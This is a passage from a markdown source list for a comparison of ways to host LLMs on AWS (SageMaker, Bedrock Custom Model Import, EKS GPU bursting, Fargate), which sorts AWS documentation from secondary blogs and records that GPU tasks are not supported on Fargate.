- [AWS: SageMaker inference feature matrix](https://docs.aws.amazon.com/sagemaker/latest/dg/model-deploy-feature-matrix.html) — the source that marks serverless scale-to-zero `N/A`
- [AWS: Deploy Qwen models with Bedrock Custom Model Import](https://aws.amazon.com/blogs/machine-learning/deploy-qwen-models-with-amazon-bedrock-custom-model-import/)

**Secondary — treat as provisional, several are vendor marketing:**

- [SageMaker async inference for LLMs](https://towardsdatascience.com/deploying-large-language-models-with-sagemaker-asynchronous-inference-c00038b70b3e/) ·
  [SageMaker endpoint types](https://notes.kodekloud.com/docs/AWS-Certified-Machine-Learning-Engineer-Associate/Deployment-and-Orchestration-of-ML-Workflows/SageMaker-Endpoint-Types-Serverless-Real-time-Asynchronous/page)
- [Bedrock pricing explained](https://caylent.com/blog/amazon-bedrock-pricing-explained) ·
  [Bedrock CMU rates, conflicting figures](https://www.cloudoptimo.com/blog/how-amazon-bedrock-pricing-works-models-tiers-and-costs/)
- [AWS EKS hybrid GPU burst sample — KEDA + Karpenter, scale the baseline only](https://github.com/brunokktro/sample-eks-hybrid-nodes-gpu-burst-scaling)
- [Baseline + serverless overflow pattern](https://blaxel.ai/blog/serverless-vs-dedicated-containers-llm-hosting-comparison) ·
  [WarmServe — prewarming replicas on idle GPUs (arXiv)](https://arxiv.org/html/2512.09472v2)
- ✅ **Fargate GPU: settled from AWS docs.** [ECS Fargate task definition parameters](https://docs.aws.amazon.com/AmazonECS/latest/developerguide/fargate-tasks-services.html) lists **`gpu` as not valid in Fargate tasks**; [ECS task definitions for GPU workloads](https://docs.aws.amazon.com/AmazonECS/latest/developerguide/ecs-gpu.html) ties GPU to **container instances** and never mentions Fargate. **The announcement's "GPU on Fargate" is not a thing.**

> **Confidence key.** AWS primary = reliable. Everything under "secondary" = one or two blogs,
> often with identical wording across sites. **Anything that reaches a slide as a number should
> be re-checked against an AWS page or measured by us.**
